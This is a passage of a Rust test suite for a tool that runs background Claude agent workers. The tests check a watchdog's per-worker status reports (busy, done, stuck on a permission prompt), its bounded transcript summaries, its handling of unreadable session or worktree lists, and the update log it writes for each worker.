        ("idle", 3, serde_json::json!({"status": "idle", "state": "done"}), 40),
        ("prompt", 4, serde_json::json!({"status": "waiting", "waitingFor": "permission prompt", "state": "blocked"}), 0),
        ("blocked", 5, serde_json::json!({"state": "blocked"}), 0),
        ("working", 6, serde_json::json!({"state": "working"}), 1),
        // E-ROUTER3.W5 (W8 result): a finished review worker was listed idle with state blocked
        ("review", 7, serde_json::json!({"status": "idle", "state": "blocked"}), 0),
    ] {
        rows.push(worker_row(&l, h, name, &sid(n), status, Some(quiet), &[]));
    }
    l.set_sessions(&rows);
    let out = facts(&l, h);
    let state = |name: &str| -> String {
        let b = blocks(&out).into_iter().find(|b| b.starts_with(&format!("{name}: "))).unwrap_or_else(|| panic!("no {name} in {out}"));
        b[name.len() + 2..].split(" · ").next().unwrap().to_string()
    };
    assert_eq!(state("busy14"), "busy");
    assert_eq!(state("busy16"), "STUCK (quiet 16m)");
    assert_eq!(state("idle"), "DONE");
    assert_eq!(state("prompt"), "STUCK (permission prompt)");
    assert_eq!(state("blocked"), "STUCK (blocked)");
    assert_eq!(state("working"), "busy");
    assert_eq!(state("review"), "DONE");
    // done and stuck first, busy last, in list order within each
    let order: Vec<String> = blocks(&out).iter().map(|b| b.split(':').next().unwrap().to_string()).collect();
    assert_eq!(order, ["busy16", "idle", "prompt", "blocked", "review", "busy14", "working"], "{out}");
}

#[test]
fn watchdog_ends_on_stop_and_when_the_router_is_gone() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    assert!(l.run(&["spawn", "w1", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    assert!(l.run(&["watchdog", "start", "r1"]).0);
    let id = |n: &str| l.sessions().iter().find(|r| r["name"] == n).unwrap()["id"].as_str().unwrap().to_string();
    let (w1, wd) = (id("w1"), id("watchdog-r1"));
    let cli = |from: usize| -> Vec<Vec<String>> { calls(&l.state)[from..].iter().map(|(_, a)| a.clone()).filter(|a| a[0] == "stop" || a[0] == "rm").collect() };

    let n0 = calls(&l.state).len();
    let (ok, out) = l.run(&["watchdog", "stop", "r1"]);
    assert!(ok && out.starts_with(&format!("STOPPED name=watchdog-r1 id={wd} ")), "{out}");
    assert_eq!(cli(n0), [vec!["stop".to_string(), wd.clone()], vec!["rm".to_string(), wd]]);

    // the router leaves: the next facts run stops the watchdog, and only it
    assert!(l.run(&["watchdog", "start", "r1"]).0);
    let wd = id("watchdog-r1");
    let rows: Vec<serde_json::Value> = l.sessions().into_iter().filter(|r| r["name"] != "r1").collect();
    l.set_sessions(&rows);
    let n0 = calls(&l.state).len();
    let out = facts(&l, home.path());
    assert_eq!(cli(n0), [vec!["stop".to_string(), wd]]);
    assert!(blocks(&out).is_empty() && !out.contains("w1"), "{out}");
    assert!(l.sessions().iter().any(|r| r["id"] == w1.as_str()));

    // an unreadable list stops nothing
    std::fs::write(l.state.join("agents-ok"), "0").unwrap();
    let n0 = calls(&l.state).len();
    let out = facts(&l, home.path());
    assert!(out.contains("cannot be read"), "{out}");
    assert!(cli(n0).is_empty());
}

/// A deterministic generator (no crate): xorshift64.
struct Rng(u64);
impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }
    fn text(&mut self, max: usize) -> String {
        const ALPHABET: [&str; 12] = ["a", "Z", " ", "\"", "\\", "\n", "\t", "\u{1}", "\u{7f}", "\u{85}", "漢", "é"];
        (0..(self.next() as usize % max)).map(|_| ALPHABET[self.next() as usize % ALPHABET.len()]).collect()
    }
}

#[test]
fn fact_block_states_a_worker_from_its_transcript_tail_within_its_bound() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let mut rows = l.sessions();
    // the last six items in order; a tool item; non-JSON skipped; thinking skipped
    let mut lines: Vec<String> = (1..=8).map(|i| assistant(serde_json::json!([{"type": "text", "text": format!("step {i}")}]))).collect();
    lines.push("not json".into());
    lines.push(assistant(
        serde_json::json!([{"type": "thinking", "thinking": "secret"}, {"type": "tool_use", "name": "Bash", "input": {"command": "cargo test"}}]),
    ));
    lines.push(serde_json::json!({"type": "user", "message": {"role": "user", "content": "do it"}}).to_string());
    rows.push(worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "busy"}), Some(0), &lines));
    // a transcript longer than the 64 KB window: its cut first line is ignored
    let big = "x".repeat(70_000);
    rows.push(worker_row(
        &l,
        h,
        "w2",
        &sid(2),
        serde_json::json!({"status": "busy"}),
        Some(0),
        &[assistant(serde_json::json!([{"type": "text", "text": big}])), assistant(serde_json::json!([{"type": "text", "text": "after the big one"}]))],
    ));
    // a quiet transcript whose subagent wrote lately: not quiet
    rows.push(worker_row(&l, h, "w3", &sid(3), serde_json::json!({"status": "busy"}), Some(30), &[]));
    let sub = h.join(format!(".claude/projects/-p/{}/subagents", sid(3)));
    std::fs::create_dir_all(&sub).unwrap();
    std::fs::write(sub.join("agent-1.jsonl"), "{}\n").unwrap();
    // no transcript at all
    rows.push(worker_row(&l, h, "w4", &sid(4), serde_json::json!({"status": "busy"}), None, &[]));
    l.set_sessions(&rows);
    let out = facts(&l, h);
    let block = |n: &str| blocks(&out).into_iter().find(|b| b.starts_with(&format!("{n}: "))).unwrap_or_else(|| panic!("no {n} in {out}"));
    let items: Vec<String> = block("w1").lines().skip(1).map(String::from).collect();
    assert_eq!(items, ["  - step 4", "  - step 5", "  - step 6", "  - step 7", "  - step 8", "  - tool Bash: {\"command\":\"cargo test\"}"], "{out}");
    assert!(!out.contains("secret") && !out.contains("not json"), "{out}");
    assert_eq!(block("w2").lines().skip(1).collect::<Vec<_>>(), ["  - after the big one"], "{out}");
    assert!(block("w3").starts_with("w3: busy · quiet 0m"), "{out}");
    let w4 = block("w4");
    assert!(w4.starts_with("w4: busy · quiet ?") && w4.lines().count() == 1, "{out}");

    // invariant: whatever the transcript and the row hold, a block is at most 2000 bytes and holds
    // no control character but its line breaks
    let mut rng = Rng(0x9e37_79b9_7f4a_7c15);
    for case in 0..12 {
        let lines: Vec<String> = (0..rng.next() % 12)
            .map(|_| match rng.next() % 3 {
                0 => assistant(serde_json::json!([{"type": "text", "text": rng.text(600)}])),
                1 => assistant(serde_json::json!([{"type": "tool_use", "name": rng.text(40), "input": {"command": rng.text(600)}}])),
                _ => rng.text(200),
            })
            .collect();
        let status = serde_json::json!({"status": "waiting", "waitingFor": rng.text(300)});
        let mut rows = l.sessions().into_iter().filter(|r| r["name"] == "r1").collect::<Vec<_>>();
        let mut row = worker_row(&l, h, "w9", &sid(100 + case), status, Some(rng.next() % 30), &lines);
        row["name"] = format!("w9{}", rng.text(80)).into();
        rows.push(row);
        l.set_sessions(&rows);
        let out = facts(&l, h);
        let b = blocks(&out);
        assert_eq!(b.len(), 1, "case {case}: {out:?}");
        assert!(b[0].len() <= 2000, "case {case}: {} bytes", b[0].len());
        assert!(!b[0].chars().any(|c| c.is_control() && c != '\n'), "case {case}: {:?}", b[0]);
    }

    // invariant: every whole output stays under 9000 bytes whatever the fleet; done and stuck
    // workers come first, every printed block is whole, and the last line counts the rest
    let fat = assistant(serde_json::json!([{"type": "text", "text": "y".repeat(400)}]));
    for n in [0u64, 1, 3, 4, 5, 8, 13, 21, 40] {
        let mut rows = l.sessions().into_iter().filter(|r| r["name"] == "r1").collect::<Vec<_>>();
        let mut stuck = 0;
        for i in 0..n {
            let status = if rng.next().is_multiple_of(3) {
                stuck += 1;
                serde_json::json!({"status": "waiting", "waitingFor": "permission prompt"})
            } else {
                serde_json::json!({"status": "busy"})
            };
            rows.push(worker_row(&l, h, &format!("f{i}"), &sid(1000 + i), status, Some(1), &vec![fat.clone(); 6]));
        }
        l.set_sessions(&rows);
        let out = facts(&l, h);
        assert!(out.len() < 9000, "{n} workers: {} bytes", out.len());
        let b = blocks(&out);
        let shown = b.len() as u64;
        if shown < n {
            assert!(out.ends_with(&format!("\n{} more workers not shown.\n", n - shown)), "{n}: {out}");
            let first_busy = b.iter().position(|x| x.contains(": busy")).unwrap_or(b.len());
            assert!(b[first_busy..].iter().all(|x| x.contains(": busy")), "{n}: stuck after busy");
            assert_eq!(b[..first_busy].len() as u64, stuck.min(shown), "{n}: stuck workers not first");
        } else {
            assert_eq!(shown, n, "{out}");
            if n == 0 {
                assert!(out.ends_with("No live worker.\n"));
            }
        }
        for x in &b {
            assert_eq!(x.lines().count(), 7, "{n}: a block was cut: {x}");
        }
    }
}

/// review r1 (B1, I4, nit): facts runs as the watchdog's prompt hook, where an exit 2 would block the
/// prompt: it always exits 0, and says what it could not read instead of reporting a wrong fleet.
#[test]
fn watchdog_facts_never_block_the_prompt_and_say_what_they_cannot_read() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path().to_str().unwrap();
    let (ok, out) = l.run_env(&["watchdog", "facts", "r1"], &[("ROUTER_CLAUDE", "/nonexistent/claude"), ("HOME", h)]);
    assert!(ok && out == "Report to r1.\nThe session list cannot be read (claude agents --json).\n", "{out}");

    std::fs::write(l.state.join("sessions.json"), "not json\n").unwrap();
    let n0 = calls(&l.state).len();
    let (ok, out) = l.run_env(&["watchdog", "facts", "r1"], &[("HOME", h)]);
    assert!(ok && out == "Report to r1.\nThe session list cannot be read (claude agents --json).\n", "{out}");
    assert!(calls(&l.state)[n0..].iter().all(|(_, a)| a[0] == "agents"), "an unreadable list stopped a session");

    // a checkout git cannot list: the worktree list is unreadable, never an empty fleet
    let l = watchdog_launcher();
    let mut rows = l.sessions();
    rows.push(serde_json::json!({"id": "w100", "sessionId": sid(1), "name": "w1", "cwd": l.wt, "kind": "background", "status": "busy"}));
    l.set_sessions(&rows);
    let bare = TempDir::new().unwrap();
    std::fs::create_dir_all(bare.path().join("scripts")).unwrap();
    std::fs::copy(root().join("scripts/router-worker.sh"), bare.path().join("scripts/router-worker.sh")).unwrap();
    let o = common::cmd("sh")
        .arg(bare.path().join("scripts/router-worker.sh"))
        .args(["watchdog", "facts", "r1"])
        .env("ROUTER_CLAUDE", &l.stub)
        .env("STUB_STATE", &l.state)
        .env("HOME", h)
        .env("GIT_CEILING_DIRECTORIES", bare.path().parent().unwrap())
        .output()
        .unwrap();
    assert!(o.status.success(), "{o:?}");
    assert_eq!(String::from_utf8_lossy(&o.stdout), "Report to r1.\nThe worktree list cannot be read (git worktree list).\n");
}

/// review r2 I2: facts reads a worker's worktree without taking its index lock, so the worker's own
/// `git add` or `git commit` never meets an index.lock left by the watchdog.
#[test]
fn watchdog_facts_leave_a_workers_index_untouched() {
    use std::os::unix::fs::MetadataExt;
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let mut rows = l.sessions();
    rows.push(serde_json::json!({"id": "w100", "sessionId": sid(1), "name": "w1", "cwd": l.wt, "kind": "background", "status": "busy"}));
    l.set_sessions(&rows);
    // a stale index: a tracked file's stat no longer matches it, so a plain `git status` rewrites it
    let tracked = std::fs::File::options().write(true).open(l.wt.join(".gitignore")).unwrap();
    tracked.set_modified(std::time::SystemTime::UNIX_EPOCH + Duration::from_secs(1_600_000_000)).unwrap();
    let index = l.main.join(".git/worktrees/wt/index");
    let before = std::fs::metadata(&index).unwrap();
    let out = facts(&l, home.path());
    assert!(out.contains("w1: busy"), "{out}");
    let after = std::fs::metadata(&index).unwrap();
    assert_eq!((before.ino(), before.mtime_nsec()), (after.ino(), after.mtime_nsec()), "facts rewrote the worker's index");
}

/// review r2 I3: a transcript facts cannot stat (it vanished between the glob and the look) costs
/// that worker its quiet minutes, never the rest of the fleet.
#[test]
fn watchdog_facts_keep_the_fleet_when_a_transcript_cannot_be_read() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let mut rows = l.sessions();
    for i in 1..=3 {
        rows.push(worker_row(&l, h, &format!("w{i}"), &sid(i), serde_json::json!({"status": "busy"}), Some(1), &[]));
    }
    l.set_sessions(&rows);
    let shim = l.state.join("nostat");
    std::fs::create_dir_all(&shim).unwrap();
    std::fs::write(shim.join("stat"), "#!/bin/sh\nexit 1\n").unwrap();
    std::fs::set_permissions(shim.join("stat"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let path = common::path_with(shim);
    let (ok, out) = l.run_env(&["watchdog", "facts", "r1"], &[("HOME", h.to_str().unwrap()), ("PATH", &path)]);
    assert!(ok, "{out}");
    let b = blocks(&out);
    assert_eq!(b.len(), 3, "{out}");
    assert!(b.iter().all(|x| x.contains(": busy · quiet ? · ")), "{out}");
}

// E-APPLIST.W2 (K15): each facts run also writes, through scripts/router-app.sh, one line per live
// worker that changed against the update log's state, a del for a worker gone, then the router's
// heartbeat; the facts block stays as it is whatever those writes do.

/// The fixture's copy of scripts/router-app.sh, run in its main checkout as the router runs it. The
/// script clears every GIT_*, so its git runs behind the test git shim, off the developer's config.
fn app(l: &Launcher, args: &[&str]) -> Output {
    let shim = l.state.join("gitshim");
    common::git_shim(&shim);
    common::cmd(l.main.join("scripts/router-app.sh")).args(args).current_dir(&l.main).env("PATH", common::path_with(&shim)).output().unwrap()
}

/// The router's start: a new run.
fn start_run(l: &Launcher) {
    let o = app(l, &["start", "r1"]);
    assert!(o.status.success(), "{o:?}");
}

/// Every line of the main checkout's update log, parsed.
fn log_lines(l: &Launcher) -> Vec<serde_json::Value> {
    std::fs::read_to_string(l.main.join(".router/app/log.jsonl"))
        .unwrap_or_default()
        .lines()
        .map(|x| serde_json::from_str(x).unwrap_or_else(|e| panic!("{e}: {x:?}")))
        .collect()
}

/// The update log's state: every value as it stands.
fn app_values(l: &Launcher) -> serde_json::Map<String, serde_json::Value> {
    let s: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(l.main.join(".router/app/state.json")).unwrap()).unwrap();
    s["values"].as_object().unwrap().clone()
}

/// One facts run with `env` added: its output and the lines it added to the log.
fn tick_env(l: &Launcher, home: &Path, env: &[(&str, &str)]) -> (String, Vec<serde_json::Value>) {
    let before = log_lines(l).len();
    let mut e = vec![("HOME", home.to_str().unwrap())];
    e.extend_from_slice(env);
    let (ok, out) = l.run_env(&["watchdog", "facts", "r1"], &e);
    assert!(ok, "{out}");
    let after = log_lines(l);
    assert!(after.len() >= before, "the log shrank: {after:?}");
    (out, after[before..].to_vec())
}

fn tick(l: &Launcher, home: &Path) -> (String, Vec<serde_json::Value>) {
    tick_env(l, home, &[])
}

/// "<op> <key>" of each line.
fn ops(lines: &[serde_json::Value]) -> Vec<String> {
    lines.iter().map(|x| format!("{} {}", x["op"].as_str().unwrap(), x["key"].as_str().unwrap_or(""))).collect()
}

/// `row` (worker_row's, in wt) moved to `cwd`.
fn at(mut row: serde_json::Value, cwd: &Path) -> serde_json::Value {
    row["cwd"] = cwd.to_str().unwrap().into();
    row
}

/// The router r1's row: a background session in the router's checkout (watchdog_launcher lists it).
fn router_row(l: &Launcher) -> serde_json::Value {
    serde_json::json!({"id": "r100", "sessionId": "r100-x", "name": "r1", "cwd": l.main, "kind": "background", "status": "idle"})
}

/// The session list with `f` applied to every row named `name`.
fn edit_row(l: &Launcher, name: &str, f: impl Fn(&mut serde_json::Value)) {
    let mut rows = l.sessions();
    for r in rows.iter_mut().filter(|r| r["name"] == name) {
        f(r);
    }
    l.set_sessions(&rows);
}

/// w1 (waiting on a permission, transcript 5 minutes old) in wt and w2 (busy, 1 minute) in wt2.
fn two_workers(l: &Launcher, h: &Path) {
    let mut rows = vec![router_row(l)];
    rows.push(worker_row(l, h, "w1", &sid(1), serde_json::json!({"status": "waiting", "waitingFor": "permission prompt"}), Some(5), &[]));
    rows.push(at(worker_row(l, h, "w2", &sid(2), serde_json::json!({"status": "busy"}), Some(1), &[]), &l.wt2));
    l.set_sessions(&rows);
}

fn tip_of(wt: &Path) -> String {
    String::from_utf8(git(wt, &["log", "-1", "--format=%h"]).stdout).unwrap().trim().to_string()
}

fn keys_of(v: &serde_json::Value) -> Vec<String> {
    v.as_object().unwrap_or_else(|| panic!("not an object: {v}")).keys().cloned().collect()
}

#[test]
fn watchdog_tick_writes_each_live_worker_and_then_the_heartbeat() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    two_workers(&l, h);
    let no_run = facts(&l, h);
    start_run(&l);
    let (out, lines) = tick(&l, h);
    assert_eq!(out, no_run, "the facts block changed");
    assert_eq!(ops(&lines), ["set worker/w1", "set worker/w2", "set router"], "{lines:?}");
    // the values the app reads, snapshot-locked: key names and order; active only checked present
    let iso = regex::Regex::new(r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$").unwrap();
    let mut w1 = lines[0]["value"].clone();
    assert_eq!(keys_of(&w1), ["state", "waiting", "session", "branch", "tip", "dirty", "active"], "{w1}");
    let active = w1.as_object_mut().unwrap().remove("active").unwrap();
    assert!(iso.is_match(active.as_str().unwrap()), "{active}");
    assert_eq!(w1, serde_json::json!({"state": "waiting", "waiting": "permission prompt", "session": sid(1), "branch": "w", "tip": tip_of(&l.wt), "dirty": 0}));
    let mut w2 = lines[1]["value"].clone();
    assert_eq!(keys_of(&w2), ["state", "session", "branch", "tip", "dirty", "active"], "{w2}");
    w2.as_object_mut().unwrap().remove("active");
    assert_eq!(w2, serde_json::json!({"state": "busy", "session": sid(2), "branch": "w2", "tip": tip_of(&l.wt2), "dirty": 0}));
    assert_eq!(keys_of(&lines[2]["value"]), ["name", "state", "workers"]);
    assert_eq!(lines[2]["value"], serde_json::json!({"name": "r1", "state": "idle", "workers": 2}));
    assert!(!out.contains("OK run="), "router-app.sh's output reached the facts: {out}");
}

#[test]
fn an_unchanged_tick_writes_only_the_heartbeat() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    two_workers(&l, h);
    start_run(&l);
    assert_eq!(tick(&l, h).1.len(), 3);
    for _ in 0..2 {
        let (_, lines) = tick(&l, h);
        assert_eq!(ops(&lines), ["set router"], "{lines:?}");
        assert_eq!(lines[0]["value"], serde_json::json!({"name": "r1", "state": "idle", "workers": 2}));
    }
}

#[test]
fn each_changed_field_writes_one_line_for_its_worker() {
    type Change = fn(&Launcher, &Path);
    let cases: [(&str, Change); 7] = [
        ("state", |l, _| edit_row(l, "w1", |r| r["status"] = "idle".into())),
        ("waiting-for", |l, _| edit_row(l, "w1", |r| r["waitingFor"] = "plan approval".into())),
        ("session", |l, _| edit_row(l, "w1", |r| r["sessionId"] = sid(9).into())),
        ("branch", |l, _| {
            git(&l.wt, &["branch", "-m", "w", "w-renamed"]);
        }),
        ("tip", |l, _| {
            git(&l.wt, &["commit", "-q", "--allow-empty", "-m", "next"]);
        }),
        ("uncommitted count", |l, _| std::fs::write(l.wt.join("new.txt"), "x\n").unwrap()),
        ("last activity", |_, h| {
            let t = std::fs::File::options().write(true).open(h.join(format!(".claude/projects/-p/{}.jsonl", sid(1)))).unwrap();
            t.set_modified(std::time::SystemTime::now() - Duration::from_secs(120)).unwrap();
        }),
    ];
    for (field, change) in cases {
        let l = watchdog_launcher();
        let home = TempDir::new().unwrap();
        let h = home.path();
        two_workers(&l, h);
        start_run(&l);
        assert_eq!(tick(&l, h).1.len(), 3, "{field}");
        let before = app_values(&l)["worker/w1"].clone();
        change(&l, h);
        let (_, lines) = tick(&l, h);
        assert_eq!(ops(&lines), ["set worker/w1", "set router"], "{field}: {lines:?}");
        assert_ne!(lines[0]["value"], before, "{field}");
    }
}

#[test]
fn a_gone_worker_is_deleted_once() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    two_workers(&l, h);
    start_run(&l);
    assert_eq!(tick(&l, h).1.len(), 3);
    // a key of the same worker that is not its line (A5's report) is never the watchdog's to delete
    let o = app(&l, &["set", "worker/w2/report", "\"done\""]);
    assert!(o.status.success(), "{o:?}");
    let rows: Vec<serde_json::Value> = l.sessions().into_iter().filter(|r| r["name"] != "w2").collect();
    l.set_sessions(&rows);
    let (_, lines) = tick(&l, h);
    assert_eq!(ops(&lines), ["del worker/w2", "set router"], "{lines:?}");
    let values = app_values(&l);
    assert!(!values.contains_key("worker/w2") && values.contains_key("worker/w2/report"), "{values:?}");
    assert_eq!(ops(&tick(&l, h).1), ["set router"]);
    // a worker that left this repository's worktrees is gone too
    edit_row(&l, "w1", |r| r["cwd"] = "/elsewhere".into());
    let (_, lines) = tick(&l, h);
    assert_eq!(ops(&lines), ["del worker/w1", "set router"], "{lines:?}");
    assert_eq!(lines[1]["value"]["workers"], 0);
}

#[test]
fn a_router_restart_rewrites_every_worker() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    two_workers(&l, h);
    start_run(&l);
    assert_eq!(tick(&l, h).1.len(), 3);
    assert_eq!(ops(&tick(&l, h).1), ["set router"]);
    let old = log_lines(&l)[0]["run"].clone();
    start_run(&l);
    let (_, lines) = tick(&l, h);
    assert_eq!(ops(&lines), ["set worker/w1", "set worker/w2", "set router"], "{lines:?}");
    assert!(lines.iter().all(|x| x["run"] != old), "{lines:?}");
}

/// Invariant over generated fleets: whatever sessions come and go, move, repeat a name or change,
/// one facts run names each key at most once, writes the heartbeat once and last, and leaves the
/// state's worker lines equal to the live workers, each holding its first-listed session.
#[test]
fn every_tick_writes_each_key_at_most_once_and_the_heartbeat_last() {
    use std::collections::{BTreeMap, HashSet};
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    start_run(&l);
    let mut rng = Rng(0x2545_f491_4f6c_dd1d);
    let statuses = [
        serde_json::json!({"status": "busy"}),
        serde_json::json!({"status": "idle"}),
        serde_json::json!({"status": "waiting", "waitingFor": "permission prompt"}),
        serde_json::json!({"state": "blocked"}),
    ];
    for t in 0..14u64 {
        let mut rows = vec![router_row(&l)];
        let mut live: BTreeMap<String, String> = BTreeMap::new();
        let mut live_rows = 0;
        for i in 0..6u64 {
            let name = format!("p{i}");
            for c in 0..rng.next() % 3 {
                let cwd = match rng.next() % 4 {
                    0 => PathBuf::from("/elsewhere"),
                    1 => l.wt2.clone(),
                    _ => l.wt.clone(),
                };
                let n = if rng.next().is_multiple_of(2) { i } else { 1000 + t * 100 + i * 10 + c };
                rows.push(at(worker_row(&l, h, &name, &sid(n), statuses[(rng.next() % 4) as usize].clone(), None, &[]), &cwd));
                if cwd != Path::new("/elsewhere") {
                    live_rows += 1;
                    live.entry(name.clone()).or_insert_with(|| sid(n));
                }
            }
        }
        l.set_sessions(&rows);
        let (out, lines) = tick(&l, h);
        let keys: Vec<&str> = lines.iter().map(|x| x["key"].as_str().unwrap()).collect();
        assert_eq!(keys.iter().collect::<HashSet<_>>().len(), keys.len(), "tick {t}: a key twice: {keys:?}");
        assert_eq!(keys.last(), Some(&"router"), "tick {t}: {keys:?}\n{out}");
        let values = app_values(&l);
        let in_state: BTreeMap<String, String> =
            values.iter().filter_map(|(k, v)| k.strip_prefix("worker/").map(|n| (n.to_string(), v["session"].as_str().unwrap_or("").to_string()))).collect();
        assert_eq!(in_state, live, "tick {t}");
        assert_eq!(values["router"]["workers"], live_rows, "tick {t}");
    }
}

#[test]
fn no_run_a_gone_router_or_an_unreadable_list_writes_nothing() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let w1 = worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "busy"}), None, &[]);
    l.set_sessions(&[router_row(&l), w1.clone()]);
    // no run: the watchdog never starts one, and makes nothing
    assert!(facts(&l, h).contains("w1: busy"));
    assert!(!l.main.join(".router/app").exists(), "facts made the app dir with no run");
    start_run(&l);
    let n0 = log_lines(&l).len();
    // the router gone: nothing, not even the heartbeat
    l.set_sessions(std::slice::from_ref(&w1));
    assert!(facts(&l, h).contains("is gone"));
    assert_eq!(log_lines(&l).len(), n0, "router gone");
    // the session list unreadable, then not JSON
    l.set_sessions(&[router_row(&l), w1.clone()]);
    std::fs::write(l.state.join("agents-ok"), "0").unwrap();
    assert!(facts(&l, h).contains("cannot be read"));
    assert_eq!(log_lines(&l).len(), n0, "list unreadable");
    std::fs::remove_file(l.state.join("agents-ok")).unwrap();
    std::fs::write(l.state.join("sessions.json"), "not json\n").unwrap();
    assert!(facts(&l, h).contains("cannot be read"));
    assert_eq!(log_lines(&l).len(), n0, "list not JSON");
    // the worktree list unreadable (a git that fails on it, and only on it)
    l.set_sessions(&[router_row(&l), w1.clone()]);
    let real = common::on_path(common::path(), "git", |p| p.is_file()).unwrap();
    let shim = l.state.join("nowt");
    std::fs::create_dir_all(&shim).unwrap();
    std::fs::write(shim.join("git"), format!("#!/bin/sh\ncase \" $* \" in *\" worktree list \"*) exit 1;; esac\nexec '{}' \"$@\"\n", real.display())).unwrap();
    std::fs::set_permissions(shim.join("git"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let path = common::path_with(&shim);
    let (out, lines) = tick_env(&l, h, &[("PATH", &path)]);
    assert!(out.starts_with("Report to r1.\n") && blocks(&out).is_empty(), "{out}");
    assert!(lines.is_empty(), "worktree list unreadable: {lines:?}");
    // and a whole tick writes again
    assert_eq!(ops(&tick(&l, h).1), ["set worker/w1", "set router"]);
}

#[test]
fn a_failing_log_write_never_drops_the_facts_block() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let fleet = |w1: &str| {
        vec![
            router_row(&l),
            worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": w1}), None, &[]),
            at(worker_row(&l, h, "w2", &sid(2), serde_json::json!({"status": "idle"}), None, &[]), &l.wt2),
        ]
    };
    // the block the changed fleet prints, taken before any run
    l.set_sessions(&fleet("idle"));
    let block = facts(&l, h);
    l.set_sessions(&fleet("busy"));
    start_run(&l);
    assert_eq!(ops(&tick(&l, h).1), ["set worker/w1", "set worker/w2", "set router"]);
    l.set_sessions(&fleet("idle"));
    let app = l.main.join(".router/app");
    let log = std::fs::read(app.join("log.jsonl")).unwrap();

    // a held lock: one writer waits it out (an instant, counting sleep), and the tick calls no other
    let shim = l.state.join("countsleep");
    std::fs::create_dir_all(&shim).unwrap();
    std::fs::write(shim.join("sleep"), format!("#!/bin/sh\necho \"$1\" >> '{}'\n", l.state.join("sleeps").display())).unwrap();
    std::fs::set_permissions(shim.join("sleep"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    std::fs::create_dir_all(app.join(".lock/99999")).unwrap();
    let path = common::path_with(&shim);
    let (out, lines) = tick_env(&l, h, &[("PATH", &path)]);
    assert_eq!(out, block, "held lock");
    assert!(lines.is_empty());
    let sleeps = std::fs::read_to_string(l.state.join("sleeps")).unwrap_or_default().lines().count();
    assert!((1..=100).contains(&sleeps), "{sleeps} polls: not exactly one writer waited on the lock");
    std::fs::remove_dir_all(app.join(".lock")).unwrap();

    // the app dir a symlink: nothing read or written through it
    let real = l.main.join(".router/app.real");
    std::fs::rename(&app, &real).unwrap();
    std::os::unix::fs::symlink(&real, &app).unwrap();
    let (ok, out) = l.run_env(&["watchdog", "facts", "r1"], &[("HOME", h.to_str().unwrap())]);
    assert!(ok && out == block, "symlinked app dir: {out}");
    assert_eq!(std::fs::read(real.join("log.jsonl")).unwrap(), log, "written through the link");
    std::fs::remove_file(&app).unwrap();
    std::fs::rename(&real, &app).unwrap();

    // no router-app.sh in the router's checkout
    let script = l.main.join("scripts/router-app.sh");
    let off = l.main.join("scripts/router-app.sh.off");
    std::fs::rename(&script, &off).unwrap();
    let (out, lines) = tick(&l, h);
    assert_eq!(out, block, "no script");
    assert!(lines.is_empty());
    std::fs::rename(&off, &script).unwrap();

    // every failure gone, the change is written
    assert_eq!(ops(&tick(&l, h).1), ["set worker/w1", "set router"]);

    // a value over router-app.sh's 512-byte cap (review L2) is clipped by bytes, never refused: the
    // worker keeps its line, the longest strings shortened first
    let l = watchdog_launcher();
    let wide = "\u{1f600}".repeat(50);
    git(&l.wt, &["branch", "-m", "w", &format!("{wide}/{wide}")]);
    let rows = vec![
        router_row(&l),
        worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "\u{1f600}".repeat(30), "waitingFor": "\u{1f600}".repeat(80)}), None, &[]),
        at(worker_row(&l, h, "w2", &sid(2), serde_json::json!({"status": "idle"}), None, &[]), &l.wt2),
    ];
    l.set_sessions(&rows);
    let block = facts(&l, h);
    start_run(&l);
    let (out, lines) = tick(&l, h);
    assert_eq!(out, block, "clipped line");
    assert_eq!(ops(&lines), ["set worker/w1", "set worker/w2", "set router"], "{lines:?}");
    let v = &lines[0]["value"];
    let n = serde_json::to_string(v).unwrap().len();
    assert!((509..=512).contains(&n), "{n} bytes: {v}");
    assert_eq!(v["state"], "\u{1f600}".repeat(20), "the shortest string kept whole");
    assert!(format!("{wide}/{wide}").starts_with(v["branch"].as_str().unwrap()));
    assert!("\u{1f600}".repeat(80).starts_with(v["waiting"].as_str().unwrap()));
    // longest first: branch and waiting end within one character's bytes of each other
    let (b, w) = (v["branch"].as_str().unwrap().len(), v["waiting"].as_str().unwrap().len());
    assert!(b.abs_diff(w) <= 4, "branch {b} B, waiting {w} B: not shortened longest first");
    assert_eq!(lines[2]["value"]["workers"], 2);
}

#[test]
fn worker_text_reaches_the_log_as_one_escaped_line() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    git(&l.wt, &["branch", "-m", "w", "odd\"quote'x"]);
    let wait = format!("say \"hi\"\nnow\t\u{1}{}", "x".repeat(300));
    l.set_sessions(&[
        router_row(&l),
        worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "waiting", "waitingFor": wait}), None, &[]),
        at(worker_row(&l, h, "Bad_Name", &sid(2), serde_json::json!({"status": "busy"}), None, &[]), &l.wt2),
    ]);
    start_run(&l);
    let (out, lines) = tick(&l, h);
